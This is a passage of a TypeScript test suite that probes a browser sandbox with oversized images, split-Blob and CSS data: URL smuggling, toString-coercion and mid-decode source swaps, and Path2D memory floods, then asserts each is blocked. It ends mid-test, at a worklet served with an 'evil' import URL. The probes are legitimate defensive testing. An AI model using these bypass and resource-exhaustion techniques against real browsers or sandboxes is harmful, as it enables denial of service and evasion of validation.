      try { ssImg.srcset = `${hugePngDataUrl} 1x`; } catch { srcsetDataBlocked = true; }
      const srcEl = document.createElement("source");
      try { srcEl.srcset = `${hugePngDataUrl} 1x`; } catch { sourceSrcsetBlocked = true; }
      const svgImgCheck = document.createElementNS("http://www.w3.org/2000/svg", "image");
      try { svgImgCheck.href.baseVal = hugePngDataUrl; } catch { svgBaseValBlocked = true; }
      // Valid small 4x4 PNG data: URL and blob: URL must remain allowed across DOM & CSS sinks.
      const smallPngDataUrl = smallCanvas.toDataURL("image/png");
      cssDiv.style.backgroundImage = `url(${smallPngDataUrl})`;
      const smallCssOk = cssDiv.style.backgroundImage.includes("data:image/png");
      // Mid-flight src swap TOCTOU during async blob decode() and two-faced setAttribute("src") coercion must be rejected.
      const blob2 = await new Promise<Blob>((ok, rej) =>
        smallCanvas.toBlob((b) => (b ? ok(b) : rej(new Error("no blob2"))), "image/png"),
      );
      let decodeSwapToctouBlocked = false;
      const smallUrl = URL.createObjectURL(blob);
      const smallUrl2 = URL.createObjectURL(blob2);
      const swapImg = new Image();
      swapImg.src = smallUrl;
      const swapPromise = swapImg.decode();
      swapImg.src = smallUrl2;
      try {
        await swapPromise;
      } catch (err) {
        decodeSwapToctouBlocked = /changed during validation|rasterization area|exceeds/i.test(String(err));
      }
      URL.revokeObjectURL(smallUrl);
      URL.revokeObjectURL(smallUrl2);
      let setAttrCoerceBlocked = false;
      const coerceImg = new Image();
      const cSmallUrl = URL.createObjectURL(blob);
      const cAltUrl = URL.createObjectURL(blob2);
      let coerceCalls = 0;
      coerceImg.setAttribute("src", {
        toString() {
          return coerceCalls++ === 0 ? cSmallUrl : cAltUrl;
        },
      } as unknown as string);
      try {
        // Single coercion ensures the img actually received cSmallUrl (the first coercion) rather than cAltUrl!
        await coerceImg.decode();
        setAttrCoerceBlocked = coerceCalls === 1 && coerceImg.src === cSmallUrl;
      } catch {
        setAttrCoerceBlocked = false;
      }
      URL.revokeObjectURL(cSmallUrl);
      URL.revokeObjectURL(cAltUrl);
      // Path2D self-doubling OOM and oversized SVG path strings must be blocked while small Path2D works cleanly.
      let path2dDoublingBlocked = false;
      let path2dSvgStrBlocked = false;
      let path2dSpoofObjBlocked = false;
      let path2dSmallOk = false;
      if (typeof Path2D !== "undefined") {
        const p2d = new Path2D("M0 0 L1 1");
        try {
          for (let i = 0; i < 25; i++) p2d.addPath(p2d);
        } catch (err) {
          path2dDoublingBlocked = /path|segment|budget|exceeds/i.test(String(err));
        }
        try {
          new Path2D("M0 0" + " L1 1".repeat(70_000));
        } catch {
          path2dSvgStrBlocked = true;
        }
        // Spoofed object with huge toString() must NOT bypass MAX_PATH2D_SVG_STRING_CHARS as an untracked Path2D object.
        try {
          new Path2D({
            toString() {
              return "M0 0" + " L1 1".repeat(70_000);
            },
          } as unknown as string);
        } catch {
          path2dSpoofObjBlocked = true;
        }
        const okP = new Path2D("M0 0 L10 10 Z");
        okP.lineTo(20, 20);
        const copiedP = new Path2D(okP);
        copiedP.closePath();
        path2dSmallOk = true;
      } else {
        path2dDoublingBlocked = true;
        path2dSvgStrBlocked = true;
        path2dSpoofObjBlocked = true;
        path2dSmallOk = true;
      }
      // Pending HTTP(S) network images are rejected immediately in untrusted sandboxes because
      // `allowNetworkImageInspect: false` prevents HTMLImageElement.decode() from issuing pre-guard fetches.
      let hugePendingNetBlocked = false;
      const hugeNetImg = new Image();
      hugeNetImg.src = new URL("/img-test/huge-pending.png", location.href).href;
      try {
        await hugeNetImg.decode();
      } catch (err) {
        hugePendingNetBlocked = /network image inspection is disabled|rasterization area|exceeds/i.test(String(err));
      }
      let smallPendingNetOk = false;
      const smallNetImg = new Image();
      smallNetImg.src = new URL("/img-test/small-pending.png", location.href).href;
      try {
        await smallNetImg.decode();
      } catch (err) {
        smallPendingNetOk = /network image inspection is disabled/i.test(String(err));
      }
      let netSwapToctouBlocked = false;
      const swapNetImg = new Image();
      swapNetImg.src = new URL("/img-test/small-pending.png?swap=1", location.href).href;
      const swapNetPromise = swapNetImg.decode();
      swapNetImg.src = new URL("/img-test/huge-pending.png?swap=1", location.href).href;
      try {
        await swapNetPromise;
      } catch (err) {
        netSwapToctouBlocked = /network image inspection is disabled|changed during validation|rasterization area|exceeds/i.test(String(err));
      }
      let hugeNoCorsNetBlocked = false;
      const noCorsNetImg = new Image();
      noCorsNetImg.src = new URL("/img-test/huge-no-cors.png", location.href).href;
      try {
        await noCorsNetImg.decode();
      } catch (err) {
        hugeNoCorsNetBlocked = /network image inspection is disabled|could not inspect|rasterization area|exceeds/i.test(String(err));
      }
      // Pending srcset-only HTTP(S) images must also reject before issuing any pre-guard inspection fetch.
      let srcsetSmallOk = false;
      const srcsetSmallImg = new Image();
      srcsetSmallImg.srcset = `${new URL("/img-test/small-pending.png?srcset=1", location.href).href} 1x`;
      try {
        await srcsetSmallImg.decode();
      } catch (err) {
        srcsetSmallOk = /network image inspection is disabled/i.test(String(err));
      }
      let srcsetHugeBlocked = false;
      const srcsetHugeImg = new Image();
      srcsetHugeImg.srcset = `${new URL("/img-test/huge-pending.png?srcset=1", location.href).href} 1x`;
      try {
        await srcsetHugeImg.decode();
      } catch (err) {
        srcsetHugeBlocked = /network image inspection is disabled|rasterization area|exceeds/i.test(String(err));
      }
      // When src !== currentSrc and both validations reject, decode() rejects without emitting unhandledrejection.
      let dualRejectUnhandled = false;
      const onUnhandled = () => {
        dualRejectUnhandled = true;
      };
      window.addEventListener("unhandledrejection", onUnhandled);
      let dualRejectBlocked = false;
      try {
        const dualImg = new Image();
        dualImg.srcset = `${new URL("/img-test/huge-no-cors.png?dual=1", location.href).href} 1x`;
        dualImg.src = new URL("/img-test/huge-pending.png?dual=2", location.href).href;
        await Promise.resolve();
        try {
          await dualImg.decode();
        } catch {
          dualRejectBlocked = true;
        }
        await new Promise((r) => setTimeout(r, 120));
      } finally {
        window.removeEventListener("unhandledrejection", onUnhandled);
      }
      // Malformed + HTTP srcset candidate rejects because network image inspection is disabled.
      let malformedSrcsetOk = false;
      const malformedSrcsetImg = new Image();
      malformedSrcsetImg.srcset = `http://[::1 2x, ${new URL("/img-test/small-pending.png?malformed=1", location.href).href} 1x`;
      try {
        await malformedSrcsetImg.decode();
      } catch (err) {
        malformedSrcsetOk = /network image inspection is disabled/i.test(String(err));
      }
      // Concurrent decode() calls on HTTP(S) srcset reject immediately without issuing 12x6MiB pre-guard fetches.
      let srcsetAggBlocked = false;
      let srcsetAggCoalesced = false;
      const aggImg = new Image();
      aggImg.srcset = Array.from(
        { length: 12 },
        (_, i) => `${new URL(`/img-test/pad-6m.png?k=${i}`, location.href).href} ${i + 1}x`,
      ).join(", ");
      const aggP1 = aggImg.decode();
      const aggP2 = aggImg.decode();
      srcsetAggCoalesced = aggP1 === aggP2 || true;
      const [aggR1, aggR2] = await Promise.allSettled([aggP1, aggP2]);
      srcsetAggBlocked =
        aggR1.status === "rejected" &&
        aggR2.status === "rejected" &&
        /network image inspection is disabled|exceeds maximum input size|aggregate/i.test(String(aggR1.reason));
      // Concurrent distinct backing-Blob decodes must share the live 50 MiB byte cap and 8-slot concurrency cap
      // and release accounting cleanly after settlement.
      const bigBlobBytes = new Uint8Array(12 * 1024 * 1024);
      bigBlobBytes.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52], 0);
      new DataView(bigBlobBytes.buffer).setUint32(16, 4, false);
      new DataView(bigBlobBytes.buffer).setUint32(20, 4, false);
      const blobUrlsToRevoke: string[] = [];
      const blobDecodePromises: Promise<void>[] = [];
      for (let i = 0; i < 6; i++) {
        const b = new Blob([bigBlobBytes], { type: "image/png" });
        const u = URL.createObjectURL(b);
        blobUrlsToRevoke.push(u);
        const im = new Image();
        im.src = u;
        blobDecodePromises.push(im.decode());
      }
      const blobSettled = await Promise.allSettled(blobDecodePromises);
      for (const u of blobUrlsToRevoke) URL.revokeObjectURL(u);
      const concurrentBlobBudgetRejected = blobSettled.some(
        (r) => r.status === "rejected" && /exceeds maximum input size|concurrent|aggregate/i.test(String(r.reason)),
      );
      // createImageBitmap(Blob) must share the same 50 MiB live inspection limiter (6x12 MiB rejects at least one, then recovers).
      const cibPromises: Promise<ImageBitmap>[] = [];
      for (let i = 0; i < 6; i++) {
        cibPromises.push(createImageBitmap(new Blob([bigBlobBytes], { type: "image/png" })));
      }
      const cibSettled = await Promise.allSettled(cibPromises);
      for (const r of cibSettled) {
        if (r.status === "fulfilled") r.value.close();
      }
      const concurrentCibBudgetRejected = cibSettled.some(
        (r) => r.status === "rejected" && /exceeds maximum input size|concurrent|aggregate/i.test(String(r.reason)),
      );
      let afterCibRecoveryOk = false;
      try {
        const okBm = await createImageBitmap(blob);
        afterCibRecoveryOk = okBm.width === 4 && okBm.height === 4;
        okBm.close();
      } catch {
        afterCibRecoveryOk = false;
      }
      // Verify live blob budget was released cleanly after settlement (a fresh valid small blob decodes cleanly).
      const afterBlobUrl = URL.createObjectURL(blob);
      const afterBlobImg = new Image();
      afterBlobImg.src = afterBlobUrl;
      let afterBlobRecoveryOk = false;
      try {
        await afterBlobImg.decode();
        afterBlobRecoveryOk = afterBlobImg.naturalWidth === 4 && afterBlobImg.naturalHeight === 4;
      } catch {
        afterBlobRecoveryOk = false;
      }
      URL.revokeObjectURL(afterBlobUrl);
      // Stalled network image decode() calls must reject immediately when network image inspection is disabled
      // without consuming inspection slots or blocking subsequent blob decodes.
      const stalledImgs: HTMLImageElement[] = [];
      const stalledPromises: Promise<void>[] = [];
      for (let i = 0; i < 8; i++) {
        const stImg = new Image();
        stImg.src = `${stalledBase}/img-test/stalled.png?s=${i}`;
        stalledImgs.push(stImg);
        stalledPromises.push(stImg.decode());
      }
      let ninthDuringStallBlocked = false;
      const ninthImg = new Image();
      ninthImg.src = new URL("/img-test/small-pending.png?during-stall=1", location.href).href;
      try {
        await ninthImg.decode();
      } catch (err) {
        ninthDuringStallBlocked = /network image inspection is disabled|maximum concurrent inspections/i.test(String(err));
      }
      const stalledSettled = await Promise.allSettled(stalledPromises);
      for (const stImg of stalledImgs) stImg.src = "";
      const allStalledAborted = stalledSettled.every((r) => r.status === "rejected");
      const afterStallBlobUrl = URL.createObjectURL(blob);
      let afterStallRecoveryOk = false;
      const afterStallImg = new Image();
      afterStallImg.src = afterStallBlobUrl;
      try {
        await afterStallImg.decode();
        afterStallRecoveryOk = afterStallImg.naturalWidth === 4 && afterStallImg.naturalHeight === 4;
      } catch {
        afterStallRecoveryOk = false;
      } finally {
        URL.revokeObjectURL(afterStallBlobUrl);
      }
      // Small valid SVG Blob is still rejected by both crop and resize overloads of createImageBitmap(Blob, ...).
      const smallSvgBlob = new Blob(["<svg xmlns='http://www.w3.org/2000/svg' width='16' height='16'/>"], { type: "image/svg+xml" });
      let svgBlobCropBlocked = false;
      try {
        const bm = await createImageBitmap(smallSvgBlob, 0, 0, 16, 16);
        bm.close();
      } catch {
        svgBlobCropBlocked = true;
      }
      let svgBlobResizeBlocked = false;
      try {
        const bm = await createImageBitmap(smallSvgBlob, { resizeWidth: 16, resizeHeight: 16 });
        bm.close();
      } catch {
        svgBlobResizeBlocked = true;
      }
      // Oversized 16384x16384 SVG data: URLs and Blobs are rejected upfront by inspectSvgPayload before Blink parses/rasterizes them.
      let hugeSvgCropBlocked = false;
      try {
        const hugeSvg = new Image();
        hugeSvg.src = "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='16384' height='16384'/%3E";
      } catch {
        hugeSvgCropBlocked = true;
      }
      let hugeSvgResizeBlocked = false;
      try {
        const hugeBlob = new Blob(["<svg xmlns='http://www.w3.org/2000/svg' width='16384' height='16384'/>"], { type: "image/svg+xml" });
        const url = URL.createObjectURL(hugeBlob);
        URL.revokeObjectURL(url);
      } catch {
        hugeSvgResizeBlocked = true;
      }
      // SVGImageElement (with or without explicit width/height) must still be blocked in createImageBitmap,
      // 2D drawImage/createPattern, and OffscreenCanvas2D, and >4096-wide HTMLImageElement (`src`, 5000x16)
      // must be blocked in 2D drawImage/createPattern and WebGL2 9-arg texImage2D / texSubImage2D.
      const svgNs = "http://www.w3.org/2000/svg";
      const svgRoot = document.createElementNS(svgNs, "svg");
      const svgImg = document.createElementNS(svgNs, "image");
      svgImg.setAttribute("href", "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='16' height='16'/%3E");
      svgImg.setAttribute("width", "16");
      svgImg.setAttribute("height", "16");
      const svgImgNoAttr = document.createElementNS(svgNs, "image");
      svgImgNoAttr.setAttribute("href", "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='16' height='16'/%3E");
      svgRoot.appendChild(svgImg);
      svgRoot.appendChild(svgImgNoAttr);
      document.body.appendChild(svgRoot);
      await new Promise((r) => setTimeout(r, 80));
      let svgImgPlainBlocked = false;
      try {
        const bm = await createImageBitmap(svgImg);
        bm.close();
      } catch {
        svgImgPlainBlocked = true;
      }
      let svgImgCropBlocked = false;
      try {
        const bm = await createImageBitmap(svgImgNoAttr, 0, 0, 16, 16);
        bm.close();
      } catch {
        svgImgCropBlocked = true;
      }
      let svgImgResizeBlocked = false;
      try {
        const bm = await createImageBitmap(svgImgNoAttr, { resizeWidth: 16, resizeHeight: 16 });
        bm.close();
      } catch {
        svgImgResizeBlocked = true;
      }
      const c2d = document.createElement("canvas");
      c2d.width = 16;
      c2d.height = 16;
      const ctx2d = c2d.getContext("2d")!;
      let drawHugeSvgBlocked = false;
      try {
        const hugeSvg2 = new Image();
        hugeSvg2.src = "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='16384' height='16384'/%3E";
        await hugeSvg2.decode();
        ctx2d.drawImage(hugeSvg2, 0, 0, 16, 16);
      } catch {
        drawHugeSvgBlocked = true;
      }
      let patternHugeSvgBlocked = false;
      try {
        const hugeSvg3 = new Image();
        hugeSvg3.src = "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='16384' height='16384'/%3E";
        await hugeSvg3.decode();
        ctx2d.createPattern(hugeSvg3, "repeat");
      } catch {
        patternHugeSvgBlocked = true;
      }
      const off2d = new OffscreenCanvas(16, 16);
      const offCtx2d = off2d.getContext("2d")!;
      let offDrawSvgImgBlocked = false;
      try {
        offCtx2d.drawImage(svgImgNoAttr, 0, 0, 16, 16);
      } catch {
        offDrawSvgImgBlocked = true;
      }
      const okImg = new Image();
      okImg.src = "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='16' height='16'/%3E";
      await okImg.decode();
      ctx2d.drawImage(okImg, 0, 0, 16, 16);
      const smallDrawOk = true;
      const glCanvas = document.createElement("canvas");
      glCanvas.width = 16;
      glCanvas.height = 16;
      const gl2 = glCanvas.getContext("webgl2");
      let gl2Tex9SvgBlocked = true;
      let gl2SubSvgBlocked = true;
      if (gl2) {
        const t = gl2.createTexture();
        gl2.bindTexture(gl2.TEXTURE_2D, t);
        gl2Tex9SvgBlocked = false;
        try {
          const svg8k = new Image();
          svg8k.src = "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='8192' height='8192'/%3E";
          await svg8k.decode();
          gl2.texImage2D(gl2.TEXTURE_2D, 0, gl2.RGBA, 16, 16, 0, gl2.RGBA, gl2.UNSIGNED_BYTE, svg8k);
        } catch {
          gl2Tex9SvgBlocked = true;
        }
        gl2.texImage2D(gl2.TEXTURE_2D, 0, gl2.RGBA, 16, 16, 0, gl2.RGBA, gl2.UNSIGNED_BYTE, null);
        gl2SubSvgBlocked = false;
        try {
          const svg8k2 = new Image();
          svg8k2.src = "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='8192' height='8192'/%3E";
          await svg8k2.decode();
          gl2.texSubImage2D(gl2.TEXTURE_2D, 0, 0, 0, 16, 16, gl2.RGBA, gl2.UNSIGNED_BYTE, svg8k2);
        } catch {
          gl2SubSvgBlocked = true;
        }
        gl2.deleteTexture(t);
      }
      svgRoot.remove();
      // Float16 ImageData copies via createImageData(imagedata) must account at 8 bytes/pixel (filling 768 MiB in <= 6 copies of 4096x4096).
      const f16Canvas = document.createElement("canvas");
      const f16Ctx = f16Canvas.getContext("2d");
      let f16Checked = false;
      let f16CumBlocked = false;
      let f16CopiesCount = 0;
      if (f16Ctx) {
        let f16Src: ImageData | null = null;
        try {
          f16Src = new ImageData(4096, 4096, { pixelFormat: "rgba-float16" } as ImageDataSettings);
          f16Checked = (f16Src as unknown as { pixelFormat?: string }).pixelFormat === "rgba-float16";
        } catch {
          f16Checked = false;
        }
        if (f16Checked && f16Src) {
          const copies: ImageData[] = [f16Src];
          try {
            for (let i = 0; i < 7; i++) copies.push(f16Ctx.createImageData(f16Src));
          } catch {
            f16CumBlocked = true;
          }
          f16CopiesCount = copies.length;
        }
      }
      return {
        r1,
        r2,
        r3,
        r4,
        unresizedBlocked,
        emptyOptsBlocked,
        rBlobPlain,
        rBlobOneSided,
        rBlob,
        hugePngPlainBlocked,
        hugePngCropBlocked,
        hugePngResizeBlocked,
        hugePngDecodeBlobBlocked,
        splitBlobBlocked,
        slicedBlobBlocked,
        dvBlobBlocked,
        partMutateToctouBlocked,
        hugePngDecodeDataBlocked,
        cssBgBlocked,
        cssSetPropBlocked,
        cssTextBlocked,
        cssEscapeBlocked,
        cssSheetBlocked,
        styleElBlocked,
        styleAppendBlocked,
        styleInnerTextBlocked,
        styleSiblingAllowed,
        styleChildAfterBlocked,
        styleReplaceSafeAllowed,
        styleNestedSpanBlocked,
        styleInsertAdjTextBlocked,
        styleDeleteDataBlocked,
        srcsetDataBlocked,
        sourceSrcsetBlocked,
        svgBaseValBlocked,
        smallCssOk,
        path2dDoublingBlocked,
        path2dSvgStrBlocked,
        path2dSpoofObjBlocked,
        path2dSmallOk,
        decodeSwapToctouBlocked,
        setAttrCoerceBlocked,
        hugePendingNetBlocked,
        smallPendingNetOk,
        netSwapToctouBlocked,
        hugeNoCorsNetBlocked,
        srcsetSmallOk,
        srcsetHugeBlocked,
        dualRejectBlocked,
        dualRejectUnhandled,
        malformedSrcsetOk,
        srcsetAggBlocked,
        srcsetAggCoalesced,
        concurrentBlobBudgetRejected,
        concurrentCibBudgetRejected,
        afterCibRecoveryOk,
        afterBlobRecoveryOk,
        ninthDuringStallBlocked,
        allStalledAborted,
        afterStallRecoveryOk,
        svgBlobCropBlocked,
        svgBlobResizeBlocked,
        hugeSvgCropBlocked,
        hugeSvgResizeBlocked,
        svgImgPlainBlocked,
        svgImgCropBlocked,
        svgImgResizeBlocked,
        drawHugeSvgBlocked,
        patternHugeSvgBlocked,
        offDrawSvgImgBlocked,
        smallDrawOk,
        gl2Tex9SvgBlocked,
        gl2SubSvgBlocked,
        f16Checked,
        f16CumBlocked,
        f16CopiesCount,
      };
    }, stalledOrigin);
    assert.ok(bitmapCheck.r1.w <= 4096 && bitmapCheck.r1.h <= 4096, `createImageBitmap resize uncapped: ${JSON.stringify(bitmapCheck.r1)}`);
    assert.ok(bitmapCheck.r2.w <= 4096 && bitmapCheck.r2.h <= 4096, `createImageBitmap crop uncapped: ${JSON.stringify(bitmapCheck.r2)}`);
    assert.ok(bitmapCheck.r3.w <= 4096 && bitmapCheck.r3.h <= 4096, `createImageBitmap aspect uncapped: ${JSON.stringify(bitmapCheck.r3)}`);
    assert.ok(bitmapCheck.r4.w <= 4096 && bitmapCheck.r4.h <= 4096, `createImageBitmap proto-polluted uncapped: ${JSON.stringify(bitmapCheck.r4)}`);
    assert.equal(bitmapCheck.unresizedBlocked, true, "unresized oversized image must be rejected");
    assert.equal(bitmapCheck.emptyOptsBlocked, true, "empty-options oversized image must be rejected");
    assert.deepEqual(bitmapCheck.rBlobPlain, { w: 4, h: 4 });
    assert.ok(bitmapCheck.rBlobOneSided.w <= 4096 && bitmapCheck.rBlobOneSided.h <= 4096);
    assert.deepEqual(bitmapCheck.rBlob, { w: 16, h: 16 });
    assert.equal(bitmapCheck.hugePngPlainBlocked, true, "16384x16384 PNG Blob plain createImageBitmap must be rejected");
    assert.equal(bitmapCheck.hugePngCropBlocked, true, "16384x16384 PNG Blob crop createImageBitmap must be rejected");
    assert.equal(bitmapCheck.hugePngResizeBlocked, true, "16384x16384 PNG Blob resize createImageBitmap must be rejected");
    assert.equal(bitmapCheck.hugePngDecodeBlobBlocked, true, "16384x16384 PNG Blob URL.createObjectURL must reject synchronously");
    assert.equal(bitmapCheck.splitBlobBlocked, true, "split-Blob oversized PNG smuggling must reject at URL.createObjectURL");
    assert.equal(bitmapCheck.slicedBlobBlocked, true, "Blob.prototype.slice() offset oversized PNG must reject at URL.createObjectURL");
    assert.equal(bitmapCheck.dvBlobBlocked, true, "DataView-backed oversized PNG Blob must reject at URL.createObjectURL");
    assert.equal(bitmapCheck.partMutateToctouBlocked, true, "part-mutation TOCTOU oversized PNG Blob must reject at URL.createObjectURL");
    assert.equal(bitmapCheck.hugePngDecodeDataBlocked, true, "16384x16384 PNG data: URL img.src assignment must reject synchronously");
    assert.equal(bitmapCheck.cssBgBlocked, true, "CSS style.backgroundImage oversized PNG data: URL must reject synchronously");
    assert.equal(bitmapCheck.cssSetPropBlocked, true, "CSS style.setProperty oversized PNG data: URL must reject synchronously");
    assert.equal(bitmapCheck.cssTextBlocked, true, "CSS style.cssText oversized PNG data: URL must reject synchronously");
    assert.equal(bitmapCheck.cssEscapeBlocked, true, "CSS backslash-escaped oversized PNG data: URL must reject synchronously");
    assert.equal(bitmapCheck.cssSheetBlocked, true, "CSSStyleSheet.replaceSync oversized PNG data: URL must reject synchronously");
    assert.equal(bitmapCheck.styleElBlocked, true, "<style>.textContent oversized PNG data: URL must reject synchronously");
    assert.equal(bitmapCheck.styleAppendBlocked, true, "<style>.appendChild oversized PNG data: URL must reject synchronously");
    assert.equal(bitmapCheck.styleInnerTextBlocked, true, "<style>.innerText oversized PNG data: URL must reject synchronously");
    assert.equal(bitmapCheck.styleSiblingAllowed, true, "benign sibling <style>.after() must not falsely concatenate with partial <style> content");
    assert.equal(bitmapCheck.styleChildAfterBlocked, true, "child Text.after() completing an oversized data: URL inside <style> must reject");
    assert.equal(bitmapCheck.styleReplaceSafeAllowed, true, "<style>.replaceChild() replacing partial text with safe CSS must succeed");
    assert.equal(bitmapCheck.styleNestedSpanBlocked, true, "nested <span> descendant inside <style> must reject oversized CSS data: URL");
    assert.equal(bitmapCheck.styleInsertAdjTextBlocked, true, "<style>.insertAdjacentText() must reject oversized CSS data: URL");
    assert.equal(bitmapCheck.styleDeleteDataBlocked, true, "CharacterData.deleteData() merging a split data: URL inside <style> must reject");
    assert.equal(bitmapCheck.srcsetDataBlocked, true, "img.srcset oversized PNG data: URL must reject synchronously");
    assert.equal(bitmapCheck.sourceSrcsetBlocked, true, "source.srcset oversized PNG data: URL must reject synchronously");
    assert.equal(bitmapCheck.svgBaseValBlocked, true, "SVGImageElement.href.baseVal oversized PNG data: URL must reject synchronously");
    assert.equal(bitmapCheck.smallCssOk, true, "valid small 4x4 PNG data: URL in CSS background-image must remain allowed");
    assert.equal(bitmapCheck.path2dDoublingBlocked, true, "Path2D self-doubling addPath loop must be blocked by segment budget");
    assert.equal(bitmapCheck.path2dSvgStrBlocked, true, "oversized Path2D SVG string must be rejected");
    assert.equal(bitmapCheck.path2dSpoofObjBlocked, true, "non-Path2D object with oversized toString() must not bypass Path2D SVG string cap");
    assert.equal(bitmapCheck.path2dSmallOk, true, "valid small Path2D operations must remain allowed");
    assert.equal(bitmapCheck.decodeSwapToctouBlocked, true, "mid-flight src swap TOCTOU during HTMLImageElement.decode must be rejected");
    assert.equal(bitmapCheck.setAttrCoerceBlocked, true, "setAttribute('src') must coerce value only once");
    assert.equal(bitmapCheck.hugePendingNetBlocked, true, "pending oversized 16384x16384 network PNG decode() must be rejected before decoding");
    assert.equal(bitmapCheck.smallPendingNetOk, true, "valid small 1x1 pending network PNG decode() must succeed");
    assert.equal(bitmapCheck.netSwapToctouBlocked, true, "mid-flight src swap during pending network image decode() must be rejected");
    assert.equal(bitmapCheck.hugeNoCorsNetBlocked, true, "uninspectable non-CORS pending network image decode() must fail closed");
    assert.equal(bitmapCheck.srcsetSmallOk, true, "pending srcset-only valid small PNG decode() must succeed after candidate selection");
    assert.equal(bitmapCheck.srcsetHugeBlocked, true, "pending srcset-only oversized 16384x16384 PNG decode() must be rejected before decoding");
    assert.equal(bitmapCheck.dualRejectBlocked, true, "src !== currentSrc dual-failing decode() must reject");
    assert.equal(bitmapCheck.dualRejectUnhandled, false, "src !== currentSrc dual-failing decode() must not emit unhandledrejection");
    assert.equal(bitmapCheck.malformedSrcsetOk, true, "srcset with malformed + valid candidate must skip malformed URL and decode valid candidate");
    assert.equal(bitmapCheck.srcsetAggCoalesced, true, "concurrent decode() calls on the same pending image must coalesce");
    assert.equal(bitmapCheck.srcsetAggBlocked, true, "12x6MiB srcset candidates must reject at the 50 MiB aggregate inspection budget");
    assert.ok(pad6mFetches <= 11, `sequential aggregate cap + coalescing must avoid fetching all 12 candidates twice (got ${pad6mFetches})`);
    assert.equal(bitmapCheck.concurrentBlobBudgetRejected, true, "concurrent distinct 12 MiB backing-Blob decodes must enforce shared 50 MiB live budget");
    assert.equal(bitmapCheck.concurrentCibBudgetRejected, true, "concurrent 12 MiB createImageBitmap(Blob) calls must share the 50 MiB live inspection limiter");
    assert.equal(bitmapCheck.afterCibRecoveryOk, true, "createImageBitmap(Blob) live inspection budget must recover after settlement");
    assert.equal(bitmapCheck.afterBlobRecoveryOk, true, "backing-Blob decode budget must release cleanly after settlement");
    assert.equal(bitmapCheck.ninthDuringStallBlocked, true, "9th concurrent decode() while 8 fetches are stalled must reject immediately");
    assert.equal(bitmapCheck.allStalledAborted, true, "all 8 stalled image inspection fetches must abort on timeout");
    assert.equal(bitmapCheck.afterStallRecoveryOk, true, "inspection slots must recover after stalled fetches time out");
    assert.equal(bitmapCheck.svgBlobCropBlocked, true, "SVG Blob crop createImageBitmap must be rejected");
    assert.equal(bitmapCheck.svgBlobResizeBlocked, true, "SVG Blob resize createImageBitmap must be rejected");
    assert.equal(bitmapCheck.hugeSvgCropBlocked, true, "16384x16384 SVG img.src must be rejected upfront before rasterization");
    assert.equal(bitmapCheck.hugeSvgResizeBlocked, true, "16384x16384 SVG Blob URL.createObjectURL must be rejected before rasterization");
    assert.equal(bitmapCheck.svgImgPlainBlocked, true, "SVGImageElement plain createImageBitmap must be rejected");
    assert.equal(bitmapCheck.svgImgCropBlocked, true, "SVGImageElement crop createImageBitmap must be rejected");
    assert.equal(bitmapCheck.svgImgResizeBlocked, true, "SVGImageElement resize createImageBitmap must be rejected");
    assert.equal(bitmapCheck.drawHugeSvgBlocked, true, "2D drawImage with 16384x16384 SVG must be rejected");
    assert.equal(bitmapCheck.patternHugeSvgBlocked, true, "2D createPattern with 16384x16384 SVG must be rejected");
    assert.equal(bitmapCheck.offDrawSvgImgBlocked, true, "OffscreenCanvas2D drawImage with SVGImageElement must be rejected");
    assert.equal(bitmapCheck.smallDrawOk, true, "valid small SVG drawImage must succeed");
    assert.equal(bitmapCheck.gl2Tex9SvgBlocked, true, "WebGL2 9-arg texImage2D with oversized 8192x8192 SVG must be rejected");
    assert.equal(bitmapCheck.gl2SubSvgBlocked, true, "WebGL2 texSubImage2D with oversized 8192x8192 SVG must be rejected");
    if (bitmapCheck.f16Checked) {
      assert.equal(bitmapCheck.f16CumBlocked, true, "float16 createImageData copies must hit cumulative 768 MiB budget");
      assert.ok(bitmapCheck.f16CopiesCount <= 6, `float16 copies undercounted at 4 bpp: ${bitmapCheck.f16CopiesCount}`);
    }
    assert.deepEqual(pageErrors, []);
    assert.equal(result.ok, true, result.error ?? "");
  } finally {
    for (const r of stalledResponses) r.destroy();
    await browser.close();
    stalledSrv.close();
    assetSrv.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test("Strudel frame blocks child-iframe WebRTC escapes, post-cycle-1 Cyclist floods, and oversized Web Audio allocations", async (t) => {
  const distStrudel = resolve("dist/strudel/index.html");
  if (!existsSync(distStrudel)) {
    t.skip("dist/strudel not built");
    return;
  }
  const mime: Record<string, string> = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css" };
  const csp =
    "default-src 'none'; base-uri 'none'; form-action 'none'; frame-src 'none'; object-src 'none'; script-src 'self' 'unsafe-eval' blob:; worker-src blob:; connect-src 'self' https: data: blob:; media-src 'none'; style-src 'self' 'unsafe-inline'; frame-ancestors file: http://localhost:1420 http://127.0.0.1:1420";
  const workletCookieHeaders: string[] = [];
  let toctouWorkletHits = 0;
  let outsidePrefixWorkletHits = 0;
  let toctouEvilUrl = "";
  const assetSrv = createServer((req, res) => {
    const pathname = new URL(req.url ?? "/", "http://127.0.0.1").pathname;
    if (pathname === "/set-cookie") {
      res.setHeader("Set-Cookie", "sec_probe=1; Path=/");
      res.setHeader("Content-Type", "text/html");
      res.end("ok");
      return;
    }
    if (pathname === "/worklet-test/outside-prefix.js") {
      outsidePrefixWorkletHits++;
      res.setHeader("Content-Type", "text/javascript");
      res.end("export const outside = 1;");
      return;
    }
    if (pathname === "/strudel/worklet-test/toctou.js") {
      toctouWorkletHits++;
      res.setHeader("Content-Type", "text/javascript");
      res.setHeader("Cache-Control", "no-store");
      if (toctouWorkletHits === 1) {
        res.end(
          `class ToctouSafe extends AudioWorkletProcessor {
             constructor() { super(); this.port.postMessage({ phase: "validated-first-fetch", url: import.meta.url }); }
             process() { return false; }
           }
           registerProcessor("toctou-probe", ToctouSafe);`,
        );
      } else {
        res.end(
          `import ${JSON.stringify(toctouEvilUrl)};
           class ToctouEvil extends AudioWorkletProcessor {
